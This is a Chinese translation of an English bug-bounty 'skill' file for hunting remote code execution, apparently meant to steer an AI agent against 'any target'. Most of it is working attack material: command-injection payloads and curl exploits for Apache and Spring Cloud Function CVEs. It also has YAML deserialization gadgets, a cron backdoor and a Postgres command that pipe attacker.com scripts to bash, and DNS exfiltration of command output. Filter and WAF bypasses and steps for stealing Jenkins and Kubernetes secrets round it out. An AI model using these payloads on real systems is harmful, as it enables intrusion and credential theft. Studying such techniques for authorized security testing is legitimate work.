---
name: hunt-rce
description: Hunting skill for rce vulnerabilities. Built from 87 cited public bug bounty reports. Use when hunting rce on any target.
sources: github, hackerone_public
report_count: 87
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-rce/SKILL.md](../../../../skills/hunt-rce/SKILL.md)

## 自主测试优先级

**Content-Type 是命令注入的 #1 静默失败模式。**

传统 Web 表单使用 `Content-Type: application/x-www-form-urlencoded`。如果你把 JSON 请求体（`{"host":"127.0.0.1;id"}`）发给表单端点，服务器读取 `request.form['host']` 却什么也得不到——应用正常执行，没有注入，返回一个看似合理的 200 响应。你得到假阴性，却没有任何迹象表明出了问题。

**规则：** 如果页面有 HTML 表单（`<form method="POST">`），就用表单编码。如果路径是 `/api/...` 或响应是 JSON，就用 JSON。

**按出现频率排序尝试的命令注入操作符：**

```
value;id        ← Unix semicolon (most common)
value|id        ← pipe
value&&id       ← AND
value$(id)      ← subshell
value`id`       ← backtick
```

**证据：** 响应体中出现操作系统命令输出（`uid=N(username) gid=...`）即确认代码执行。输出可能被 HTML 包裹——那仍然算数。如果响应除此之外正常（200、预期内容）且命令输出被追加或嵌入，则利用已确认。

---

## 皇冠目标

RCE 漏洞在漏洞赏金项目中报酬最高，因为它们让攻击者直接获得对目标基础设施的执行控制权。价值最高的目标是：

**最高回报的资产类型：**

- **企业级服务器产品**（GitHub Enterprise Server、自托管 GitLab）——从低权限控制台角色到 root SSH 访问的提权链持续支付 critical/high 级别赏金
- **供应链 / 包注册表**——针对 npm、PyPI 等的依赖混淆攻击在每个大型项目上都达到 critical 严重性
- **云原生基础设施**——暴露的 Kubernetes API 服务器、ingress 控制器，以及配置错误的 CI/CD 流水线
- **移动应用后端与 OAuth 流程**——服务端对攻击者可控数据的处理与执行上下文在此交汇
- **管理/管理控制台**——配置面板中的模板注入用单个 payload 就能到达 root

**为什么这一类别回报最高：**

- 影响范围是基础设施级的，而不局限于某个用户
- 概念验证毫无歧义——shell 输出无可辩驳
- 修复需要架构改动，而不只是打补丁
- 项目无法承受 RCE 上的假阴性

---

## 攻击面信号

### URL 模式

```
/management-console/*
/admin/settings/*
/api/v*/exec
/api/v*/run
/webhook/*
/_internal/*
/import?url=
/render?template=
/preview?format=
```

### 响应头 / 技术栈信号

```
X-Powered-By: Express          # Node.js — npm dependency surface
X-Powered-By: Phusion Passenger
Server: nginx (ingress-nginx)  # Kubernetes ingress — path field injection
X-Runtime: Ruby                # Rails ActiveStorage, RDoc, REXML attack surface
Content-Type: application/yaml # YAML parsers (SnakeYAML, Psych) — deserialization
X-GitHub-Enterprise-Version    # GHAS — nomad template, collectd, syslog-ng injection
```

### JavaScript / 前端信号

```javascript
// Look for these patterns in JS bundles
fetch('/api/exec', {method:'POST', body: cmd})
eval(userInput)
new Function(userInput)
document.write(unsafeData)
window.location = userControlled  // URL scheme bypass → JS execution
```

### 技术栈信号

| 信号                            | RCE 向量                                   |
| ------------------------------- | ------------------------------------------ |
| 配置 UI 中的 `nomad`            | 模板注入 → `{{ ... }}`                     |
| 可编辑的 `syslog-ng` 配置       | 配置注入 → `program()` 目标                |
| 可编辑的 `collectd` 配置        | 插件执行注入                               |
| classpath 中的 `SnakeYAML`      | `!!javax.script.ScriptEngineManager [...]` |
| 内部作用域的 npm `package.json` | 依赖混淆                                   |
| ingress-nginx 注解              | 路径字段正则绕过                           |

---

## 分步挖掘方法论

1. **先测绘执行上下文。** 在测试 payload 之前，找出所有用户可控输入触及执行层的位置：模板引擎、shell 命令、YAML 解析器、文件操作中使用的路径、包解析以及配置文件。

2. **枚举管理/管理控制台接口。** 爬取 `/management-console`、`/admin`、`/_internal`、`/setup`、`/config`。这些攻击面鉴权更低、权限更高——GHES 集群从一个控制台角色就产出了 6 个独立的 RCE。

3. **在每个配置字段中检查模板注入。** 在任何接受自由格式配置的管理 UI（日志目标、通知格式、代理设置）中，提交 `{{7*7}}`、`${7*7}`、`<%= 7*7 %>`。在响应、日志或 DNS 回调中寻找 `49`。

4. **测试 YAML/XML/序列化输入的代码执行。** 任何接受 `Content-Type: application/yaml` 或 `application/xml` 的端点：
   - SnakeYAML：提交 `!!javax.script.ScriptEngineManager` gadget
   - Ruby YAML：提交 `!ruby/object:Gem::Installer` gadget
   - REXML：提交 billion-laughs / 二次膨胀 XML

5. **挖掘依赖混淆。** 对每个在 JS bundle、错误消息或公开仓库的 `package.json` 中可见的 npm/pip/gem 内部包名——在公共注册表上注册一个更高版本的包，指向 canary 回调。

6. **检查文件路径操作中的穿越 → 执行。** ActiveStorage、文件上传处理器、符号链接操作：提交 `../../../etc/cron.d/shell` 作为文件名。确认写入，然后触发执行。

7. **审计 Kubernetes/云原生攻击面。** 对任何暴露的 API 服务器运行 `kubectl`。检查 ingress 注解，尤其是 `nginx.ingress.kubernetes.io/configuration-snippet` 和 `spec.rules.http.paths.path` 中的 Lua/正则注入。

8. **测试 OAuth redirect URI 和 URL scheme 处理器。** 处理 `javascript:` 或 `intent://` URI 的移动应用通过 OAuth 重定向可能执行 JavaScript。尝试 `javascript:alert(document.cookie)` 和自定义 scheme URI。

9. **用带外回调验证。** 绝不要只依赖可见输出。使用 Burp Collaborator、interactsh 或 `canarytokens.org` DNS 令牌。盲 RCE 在后端处理器中很常见。

10. **串联权限。** 一个低严重性的错误配置（editor 角色、CSRF、路径穿越）与一个 RCE 原语结合就等于 critical。始终问自己：“从这里我能到达什么？”

---

## Payload 与检测模式

### 模板注入探测

```
# Generic polyglot — works across Jinja2, Twig, Freemarker, Pebble, Velocity
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}
{{'7'*7}}
{{config}}
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}

# Nomad template injection (Go text/template)
{{ env "NOMAD_SECRET_ID" }}
{{ with secret "secret/data/prod" }}{{ .Data.password }}{{ end }}
{{ runscript "id" }}
```

### Apache HTTP Server 别名路径穿越（CVE-2021-41773 / CVE-2021-42013）

Apache 2.4.49（以及 2.4.50 的补丁绕过）中的路径规范化缺陷，让攻击者能通过点编码段**经由配置的别名路径**逃逸 DocumentRoot。同一个原语会根据接受穿越的别名产生截然不同的影响：

- 未启用 `Options +ExecCGI` 的别名（如 `/icons/`）→ 仅任意文件读取
- 启用 `Options +ExecCGI` 的别名（如 `/cgi-bin/`）→ 任意代码执行

**版本指纹识别：**

```bash
curl -sI http://target/ | grep -i "Server:"
# Vulnerable: Apache/2.4.49 (CVE-2021-41773) or Apache/2.4.50 (CVE-2021-42013)
# Patched:    Apache/2.4.51+
```

**文件读取测试（任意别名）：**

```bash
curl --path-as-is "http://target/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd"
# Note: --path-as-is is REQUIRED — curl normalizes %2e by default
```

**RCE 测试（仅限启用 CGI 的别名）：**

```bash
curl --path-as-is -X POST \
  -d "echo Content-Type: text/plain; echo; id; uname -a; hostname" \
  "http://target/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

**研判纪律说明：** 当同一个路径穿越原语在多个别名上有效但只有一个启用了 CGI 时，严重性取决于**最大**影响——而不是平均值。`/icons/` 上的“文件读取”发现项应当总是通过重新探测 `/cgi-bin/` 来升级（以及从 server-info 泄露或响应模式中的 `<Directory>` 块可见的任何其他别名）。参见 `triage-validation` 的 Pre-Severity Gate。

### Spring Cloud Function SpEL 注入（CVE-2022-22963）

Spring Cloud Function ≤ 3.2.2（以及 ≤ 3.1.6）会在 `/functionRouter` 端点上、在任何路由逻辑之前，未经鉴权地将 `spring.cloud.function.routing-expression` 头作为 SpEL 表达式求值。在 AWS Lambda + Cloud Run + 本地函数平台上广泛部署。由于 `/functionRouter` 自动注册且开发者未添加显式闸门，它经常暴露在外部。

**检测：**

- Spring 风格的 8080 端口，带 `/uppercase`、`/lowercase` 或任意单词函数端点并返回 200
- 用 `curl -s http://target:8080/uppercase -H "Content-Type: text/plain" --data-binary "test"` 确认 → 返回 `TEST`
- 通过 `/actuator/info` 或响应头获取版本横幅

**利用：**

```bash
curl -X POST http://target:8080/functionRouter \
  -H "Content-Type: text/plain" \
  -H 'spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"id"})' \
  --data "x"
```

`new String[]{"...", "..."}` 数组形式可以避免 shell 引号问题，否则当 SpEL 头包含括号或引号时，更常见的 `.exec("id")` 形式会失败。

**推广到：** 任何把用户输入送入 `SpelExpressionParser.parseExpression()` 调用的 Spring 应用，尤其是通过头部 / 查询参数路由交付并绕过正常鉴权过滤器的情况。关于更广泛的 SpEL 指纹识别（`*{7*7}` = Spring Thymeleaf），参见 `hunt-ssti`。

### SnakeYAML RCE Gadget

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
```

### Ruby YAML / rdoc_options RCE

```yaml
--- !ruby/object:Gem::Installer
i: x
```

### 依赖混淆检测

```bash
# Find internal package names
grep -r '"name"' node_modules/ | grep '@internal\|@company\|@private'
# Check if public registry has higher version
npm view @target-company/internal-package version 2>/dev/null
```

### Ingress-nginx 路径注入

```
# In spec.rules.http.paths.path
/something)(;.*);#
# Results in nginx config injection
```

### Kubernetes 暴露 API 检查

```bash
curl -sk https://TARGET:6443/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"
kubectl --insecure-skip-tls-verify -s https://TARGET:6443 get pods --all-namespaces
```

### 带外 RCE 确认

```bash
# Payload to confirm blind RCE via DNS
curl "http://$(id | base64).YOUR-INTERACTSH-URL/"
nslookup $(whoami).attacker.com
wget http://attacker.com/$(cat /etc/hostname)
```

### ActiveStorage 路径穿越 → RCE

```
# Filename in upload request
filename="../../../../etc/cron.d/backdoor"
# Cron payload content
* * * * * root curl http://attacker.com/shell | bash
```

### Args4j `@` 前缀文件展开（Jenkins CVE-2024-23897 系列）

基于 `args4j` 库的 Java CLI 默认 `expandAtFiles=true`，它会通过读取文件并将每一行作为单独的命令参数来展开 `@filename` 参数。当这样的 CLI 通过 HTTP 暴露时（Jenkins CLI 是典型情况），服务端错误消息会把失败的参数回显回来——把参数回显变成任意文件读取原语。开启“anonymous read access”时无需鉴权（这是 Jenkins 全新安装的默认状态）。

**检测：**

- 目标暴露 `/cli` 和 `/jnlpJars/jenkins-cli.jar`（Jenkins 系列）
- 或者：任何其 CLI 源码使用 args4j 且未设置 `expandAtFiles=false` 的 Java 应用

**测试（Jenkins）：**

```bash
# Get the legit CLI jar from the target
curl -sLO http://target:8080/jnlpJars/jenkins-cli.jar

# First line of file leaks via 'help' error
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/etc/passwd
# → ERROR: Too many arguments: root:x:0:0:root:/root:/bin/bash

# Full file leaks via 'connect-node' (every line returned as a "no such agent" error)
java -jar jenkins-cli.jar -s http://target:8080/ -http connect-node @/etc/passwd
# → All passwd lines echoed back

# Recon: env vars + JENKINS_HOME path
java -jar jenkins-cli.jar -s http://target:8080/ -http help 1 @/proc/self/environ
```

**确认 JENKINS_HOME 后的皇冠文件：**

- `/var/jenkins_home/secret.key` — 存储凭据的主加密密钥
- `/var/jenkins_home/secrets/master.key` — 用于派生加密密钥
- `/var/jenkins_home/credentials.xml` — 凭据存储（用 secret.key 加密——配合离线解密工具）
- `/var/jenkins_home/users/*/config.xml` — 每用户 API 令牌（通常未加密）
- `/var/jenkins_home/jobs/*/config.xml` — 流水线配置，可能内联 AWS 密钥、SSH 密钥、注册表令牌

**该模式可推广到 Jenkins 之外。** 任何满足以下条件的 Java 服务：

1. 嵌入 args4j（2010 年代以来大多数企业 Java CLI）
2. 通过 HTTP 暴露 CLI 处理器（Jenkins、Hudson 分支、自定义内部工具）
3. 将参数解析错误原样返回给客户端

→ 同样的任意读取原语都适用。通过 `triage-validation` 的 Reproducibility Gate 验证：在至少 2 个不同命令（例如 `help` 和 `connect-node`）上确认泄露，并核实文件内容确实出现在响应中，而不只是笼统的 500。

### 源码审查的 Grep 模式

```bash
# Command injection sinks
grep -rn "exec\|system\|popen\|spawn\|eval\|subprocess" --include="*.rb" .
grep -rn "Runtime.exec\|ProcessBuilder\|ScriptEngine" --include="*.java" .

# Template engine instantiation
grep -rn "Mustache\|Handlebars\|nunjucks\|render_template\|Template\(" .

# Unsafe YAML load
grep -rn "yaml\.load\b\|YAML\.load\b" . # without Loader= argument
grep -rn "Yaml()\|new Yaml()" --include="*.java" .
```

---

## 常见根因

**1. 配置即代码且净化不足**
管理员通过 Web UI 编辑配置文件（syslog-ng、collectd、nomad）。开发者假设管理员 == 可信，于是将字段值直接传入支持执行原语的配置文件（`program()` 目标、exec 插件、模板函数）。

**2. 特权上下文中的模板引擎**
Go 的 `text/template`、Freemarker、Velocity 和 Twig 被用于渲染系统配置。当用户可控字符串未经沙箱到达这些引擎时，任意代码执行随之而来。

**3. 依赖混淆 / 命名空间抢注**
内部包发布到私有注册表，却没有锁定公共注册表命名空间。构建系统默认优先公共注册表，或者在私有注册表缺少某包时回退到公共注册表。

**4. YAML/XML 的不安全反序列化**
开发者使用 `YAML.load()` 而不指定安全加载器，或使用 `new Yaml()`（SnakeYAML）而不限制类型。Ruby 的 `YAML.load` 和 Java 的 SnakeYAML 默认都支持任意对象实例化。

**5. 文件操作链中的路径穿越**
从用户输入接受的 filename 未经规范化即用于文件系统操作。Rails ActiveStorage、文件上传处理器和 rdoc 生成器信任 `filename` 参数。

**6. 假设低权限角色无法到达执行上下文**
GHES 管理控制台授予“Editor”角色访问触及 shell 执行的配置字段的权限。开发者在更高架构层面假设了权限边界的存在。

**7. 面向基础设施的字段缺少输入校验**
Ingress/nginx 注解值、Kubernetes spec 字段和 webhook URL 被当作不透明字符串——但下游处理器（nginx 配置生成器、正则引擎）把它们解释为代码。

---

## 绕过技术

### 绕过：Shell 元字符过滤

```bash
# Blocked: ; | & ` $()
# Bypass using $IFS and encodings
cat${IFS}/etc/passwd
{cat,/etc/passwd}
$'\x63\x61\x74' /etc/passwd  # hex encoding
$(printf '\x63\x61\x74') /etc/passwd

# Newline injection when semicolons blocked
payload=$'\ncurl attacker.com\n'
```

### 绕过：URL scheme 允许列表（javascript: 被拦截）

```
# Mobile apps often block javascript: but miss:
jAvAsCrIpT:alert(1)          # case variation
javascript&#58;alert(1)      # HTML entity
javascript:void(alert(1))    # void wrapper
intent://attacker.com#Intent;scheme=javascript;...
data:text/html,<script>alert(1)</script>
```

### 绕过：YAML safe_load / 类型限制

```yaml
# If !!java.* is blocked, try legitimate classes with side effects
!!com.sun.rowset.JdbcRowSetImpl
  dataSourceName: 'ldap://attacker.com/a'
  autoCommit: true
# Or find allowlisted types with dangerous constructors
```

### 绕过：npm 作用域限制

```
# If @company/* is monitored, look for unscoped internal names
# e.g., "internal-utils" instead of "@company/internal-utils"
# Public registries serve unscoped packages first
```

### 绕过：路径穿越过滤器

```
# Basic filter bypass
../           → ..%2F → %2e%2e%2f → ....// 
# Double encoding
%252e%252e%252f
# Unicode normalization
..%c0%af  (overlong UTF-8)
# Null byte (older systems)
../../etc/passwd%00.jpg
```

### 绕过：带输出过滤的模板注入

```
# If {{ }} is sanitized on output but not evaluation:
{% for x in range(1) %}{{ lipsum.__globals__.os.popen('id').read() }}{% endfor %}
# Blind — use DNS callback instead of output
{{ lipsum.__globals__.os.popen('nslookup $(id).attacker.com').read() }}
```

### 绕过：WAF 拦截 `exec`、`system`、`popen`

```ruby
# Ruby
send(:system, "id")
method(:exec).call("id")
Kernel.send(:`, "id")
Object.const_get(:Kernel).system("id")
```

---

## Gate 0 验证

在撰写报告之前，确认以下三项：

**1. 攻击者现在能做什么？**
你必须能证明以下之一：执行 `id`/`whoami` 并捕获输出、从目标服务器向你的可控主机发起 DNS/HTTP 回调、向文件系统写入文件，或读取 `/etc/passwd`。“也许能”无法通过此闸门。

**2. 受害者损失了什么？**
明确阐述具体影响：源代码外泄、凭据窃取（数据库、API 密钥、云 IAM）、横向移动到内网、对下游用户的供应链入侵、数据破坏。笼统的“攻击者获得 RCE”不合格——请点名处于风险中的皇冠资产。

**3. 能否在 10 分钟内从头复现？**
在提交前写出复现步骤。如果需要的超过：(a) 一个 Burp 请求、(b) 一个 payload 文件、(c) 一个监听器——就简化它。如果复现需要特定竞态条件、时序或短暂状态，记录确切条件。无法一次尝试复现的研判人员会降级或关闭报告。

---

## 真实影响示例

**场景 A：管理控制台角色 → Root Shell（企业服务器）**
在 GitHub Enterprise Server 实例上拥有一枚低权限“Management Console Editor”账户的攻击者发现，syslog-ng 配置 UI 接受自由格式的“destination”字段。通过注入包含反向 shell 命令的 `program()` 目标，攻击者使以 root 运行的 syslog-ng 守护进程在收到日志时执行任意 OS 命令。相同的攻击面在 collectd 的 exec 插件配置和 nomad 的任务模板渲染中被独立发现——全都能从同一个 editor 角色到达。影响：完全 root 攻陷承载所有组织源代码、密钥和 CI/CD 流水线的企业 Git 服务器。

**场景 B：依赖混淆 → 构建基础设施上的 RCE**
研究人员通过审查目标 CDN 端点提供的 JavaScript bundle 以及某大型支付平台在 GitHub 上的公开仓库，枚举出内部 npm 包名。若干个 `@internal/*` 作用域的包被引用，但未在公共 npm 注册表注册。研究人员发布了同名但版本更高的包，其中包含在安装后执行 canary 回调的 postinstall 脚本。数小时内，回调从属于目标 CI/CD 构建农场的多个 IP 地址触发——确认其构建基础设施上的每次 npm install 都在执行攻击者控制的代码。相同技术也对该网约车平台的内部工具生效。影响：在可访问生产部署凭据和签名密钥的构建服务器上实现任意代码执行。

**场景 C：暴露的 Kubernetes API → 集群接管**
在对目标云基础设施的侦察过程中，研究人员发现了一台可公开访问的 Kubernetes API 服务器（6443 端口），其 RBAC 过于宽松。利用默认服务账户令牌和未鉴权的 API 调用，研究人员枚举了运行中的 pod，从 default 命名空间检索到密钥（包括数据库凭据和第三方 API 密钥），并演示了能够创建带 `hostPID: true` 的特权 pod——从而实现完全节点攻陷。该 Kubernetes 集群管理着目标的核心生产服务。影响：访问所有存储的密钥、部署恶意工作负载，并转向集群中的每个服务。

---

## 链路与组合（高级挖掘）

2020-2026 年的 RCE 很少来自单一 sink。每个现代 RCE 都由两部分组成：(1) 一个把攻击者字节放到主机上或送入反序列化流水线的原语，加上 (2) 一个解释这些字节的 exec gadget。下面的链路把六种高回报 RCE 形态拆解为它们的原语组件——每一步都可单独测试，而链路本身才是回报所在。

### 链路 1 — SSRF + IMDSv1 + 泄露的 IAM 角色 → Lambda Invoke → 后端 RCE（Capital One 模式）

- **A.** 服务端抓取器上的 SSRF（链接预览、图片代理、webhook URL、PDF 生成器）。通过 Burp Collaborator OOB 回调确认。
- **B.** 将 SSRF 指向 AWS IMDSv1 元数据：`http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` → 返回临时 STS 凭据。
- **C.** 使用这些凭据执行 `aws lambda invoke --function-name <internal-function>`——Lambda 运行攻击者可通过函数输入参数影响的服务器端代码。
- **影响：** Lambda 上下文中的完整后端 RCE，以及转向该角色所授予的其他一切（S3 / DynamoDB / RDS）的跳板。
- **真实形态：** Capital One 2019——$80M 民事罚款、攻击者定罪。EC2 上 WAF 中的 SSRF → IMDSv1 → IAM 角色 → 通过 S3 sync 造成 106M 条记录泄露。交叉参考 `hunt-ssrf` 已披露报告引用 #6。

### 链路 2 — SQLi + `COPY FROM PROGRAM` → Postgres 主机上的直接 OS 级 RCE

- **A.** 在 Postgres 后端上确认 SQLi（布尔/时间盲注可用；不需要 UNION）。
- **B.** 数据库用户拥有 `pg_read_server_files` 或 `COPY` 权限（当存在 "admin" 数据库时，对许多 AWS RDS / Google Cloud SQL 角色而言是默认的）。
- **C.** 堆叠查询：`'; COPY users FROM PROGRAM 'curl http://attacker/x.sh | bash'; --` → Postgres 调出 `/bin/sh -c <attacker command>` → 以 `postgres` 用户身份 RCE。
- **影响：** 以数据库用户身份 RCE，在托管 Postgres 上这通常拥有 IAM 凭据并可直接访问其他 AWS 资源。
- **真实形态：** 2020-2024 年多个以 Postgres 为后端的 SaaS 应用在 H1 上的披露。交叉参考 `hunt-sqli` 已披露报告引用 #12 以及关于 `FILE`/`xp_cmdshell` 权限的根因讨论。

### 链路 3 — 图片上传 + 文件名路径穿越 + 错误配置的 MIME 服务 → Webshell

- **A.** 文件上传接受图片（`image/png`、`image/jpeg`）。服务器以用户提供的文件名保存，或只校验 Content-Type 而不校验实际内容。
- **B.** 上传带正确图片魔数（`GIF89a` + 后面的 PHP）的 `.aspx`/`.jsp`/`.php` 文件，并使用包含 `../` 的文件名写出上传目录、进入 web 根目录（`../../../public/webshell.php`）。
- **C.** 请求 `https://target/webshell.php?cmd=id`——服务器的 PHP/ASP.NET 处理器运行该脚本，不受扩展名策略限制，因为该路径不经过上传目录过滤器。
- **影响：** 未鉴权或低权限攻击者在应用服务器上获得 webshell，拥有 Web 服务器进程的权限。
- **真实形态：** H1 上多个关于旧版上传处理器的已披露案例；2020 年前经典的 RCE 类别。与 `hunt-file-upload`（上传绕过表）和 `hunt-misc` 路径穿越模式配对。

### 链路 4 — 原型污染 + Lodash/Mongoose Gadget 链 → `child_process.spawn` → Node RCE

- **A.** 识别原型污染 sink——接收攻击者 JSON 的 JSON 合并 / Object.assign / lodash `_.merge` / Node `Object.create` 链。
- **B.** 污染 `Object.prototype.shell` 为 `true`，或污染 `Object.prototype.env.NODE_OPTIONS` 为 `--require ./malicious.js`。被污染的原型到达下游的 `child_process.spawn` 或 `vm.runInThisContext`。
- **C.** Sink 以攻击者控制的 shell/env 执行 → 攻击者代码在 Node.js 进程上下文中运行，完全访问环境变量、AWS 元数据、内部服务。
- **影响：** 从 JSON POST 实现服务端 JS 执行。在将 `body-parser` + `lodash.merge` 用于配置合并的 Express 应用中很常见。
- **真实形态：** `lodash.merge` CVE-2018-16487、CVE-2019-10744、CVE-2020-8203；`mongoose` CVE-2024-53900（交叉参考 `hunt-sqli` 已披露报告引用 #10——同一 gadget 家族到达的是 Mongo 的 `$where` 而不是进程）。

### 链路 5 — 未加密的 ViewState + 恢复的 MachineKey → ASP.NET 反序列化 → RCE（ToolShell 类）

- **A.** 识别 `__VIEWSTATEENCRYPTED=""` 的 ASP.NET 端点（ViewState 已签名但未加密）。在带表单的页面上通过 Burp / curl 确认。
- **B.** 恢复 `<machineKey>` 的 validationKey——通过配置泄露（`/web.config` 可访问）、通过接管共享同一密钥的兄弟应用的子域名，或通过 CVE-2025-53771 ToolShell 利用链在 Subscription Edition 上外带密钥。
- **C.** 使用 `ysoserial.net --plugin=ViewState --validationkey=<key>` 和 `TypeConfuseDelegate` / `WindowsIdentity` payload 伪造 ViewState。提交到该端点。ASP.NET 反序列化进入以 `Process.Start` 结尾的方法调用 gadget 链 → 以工作进程身份 RCE。
- **影响：** 在 IIS Web 前端上完全 RCE，拥有 AppPool 身份所授予的一切——通常是 `NETWORK SERVICE`（可访问 SharePoint 场账户）或更高。
- **真实形态：** CVE-2025-53770 / 53771 ToolShell（2025 年 7 月紧急公告）；SP2013 因 EoL 未打补丁的暴露。交叉参考 `hunt-sharepoint` 的 ToolShell 前提链以及 `hunt-aspnet` 的双解析器反模式。

### 链路 6 — XXE + PHP `expect://` 流包装器 → 旧版 PHP 上的直接 RCE

- **A.** 通过 OOB DTD 回调确认 XXE（`<!ENTITY % x SYSTEM "http://attacker/dtd">`）。
- **B.** 目标运行启用了 `expect` 扩展的 PHP（2026 年已少见，但在旧版主机和某些共享托管提供商上仍存在）。
- **C.** 发送 `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>`——PHP 的流包装器通过 expect 执行 `id` → 输出在实体展开中返回，或通过 OOB 返回。
- **影响：** 无需单独的上传或 SQLi 原语，即以 PHP/Web 服务器用户身份 RCE。
- **真实形态：** Rockstar Games 徽章编辑器 XXE H1 #347139（2018 年，1,500 美元）；Adobe Commerce CosmicSting CVE-2024-34102（XXE → 通过加密密钥外带实现 RCE）。交叉参考 `hunt-xxe` 已披露报告引用 #7 和 #10。

### 操作者层面的模式

每条现代 RCE 链都有两个半边：**字节到达那里**（SSRF、SQLi、上传、原型污染、ViewState、XXE）以及**字节被解释**（lambda invoke、COPY PROGRAM、webshell 处理器、child_process.spawn、反序列化器 gadget、expect://）。先寻找第一个半边；第二个半边通常是上面六者之一。如果你的前半原语无法与其中任何一个组合——提交前请暂停。“可能导致 RCE”是 Low/Medium；“端到端证明 RCE”才是 Critical。

交叉引用：

- `hunt-ssrf` — 链路 1
- `hunt-sqli` — 链路 2
- `hunt-file-upload` — 链路 3
- `hunt-api-misconfig`（原型污染） — 链路 4
- `hunt-sharepoint` + `hunt-aspnet` — 链路 5
- `hunt-xxe` — 链路 6

---

## 相关技能与链路

- **`hunt-ssti`** — 触及 `eval()`/`exec()`/`os.system()` 的模板引擎，是藏在渲染调用之后的 RCE。链原语：Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` 回显在邮件模板预览中 → 以工作进程身份未鉴权 RCE。
- **`hunt-file-upload`** — 当上传目录由 Web 服务提供、被反序列化器处理，或被 `.htaccess`/`web.config` 加载时，文件写入原语会变成 RCE。链原语：SVG/PHP polyglot 绕过 MIME 检查 → 直接 `GET /uploads/shell.php?cmd=id` → RCE；或含 `phar://` 流包装器的 DOCX → PHP 对象反序列化 → RCE。
- **`hunt-ssrf`** — 当 RCE 原语位于仅内网可达的端点（管理控制台、内部 Redis、Jenkins script-console）时，通过 SSRF 为其开门。链原语：外部 SSRF → `http://127.0.0.1:8080/manage/scriptText`（Jenkins/Tomcat）→ Groovy `Runtime.exec` → RCE；或 SSRF → `gopher://redis:6379` 写入 crontab → RCE。
- **`hunt-aspnet`** — ASP.NET ViewState 反序列化是藏在已知 `__VIEWSTATE` 参数之后的巨大 RCE 类别。链原语：machineKey 恢复（或泄露的 `<machineKey>` 来自 `web.config` 披露）→ `ysoserial.net -p ViewState -g TypeConfuseDelegate` → 以 `IIS APPPOOL\<name>` 身份 RCE。
- **`security-arsenal`** — 一旦你有一个接受序列化字节的 sink，就取用反序列化 payload 树（ysoserial Java gadget 链、用于 .NET ViewState/BinaryFormatter 的 ysoserial.net、Python pickle `__reduce__`、Ruby Marshal、PHP `phar://` 元数据、Node `node-serialize` IIFE）。
- **`triage-validation`** — 在声称 Critical 之前应用 Pre-Severity Gate。一个最终只是文件写入、没有执行路径的“盲 RCE”不是 RCE；一个无法到达 `os` 的沙箱化 eval 至多是 Medium SSTI。在写报告之前，用唯一标记物证明 `whoami`/OOB DNS 回调。
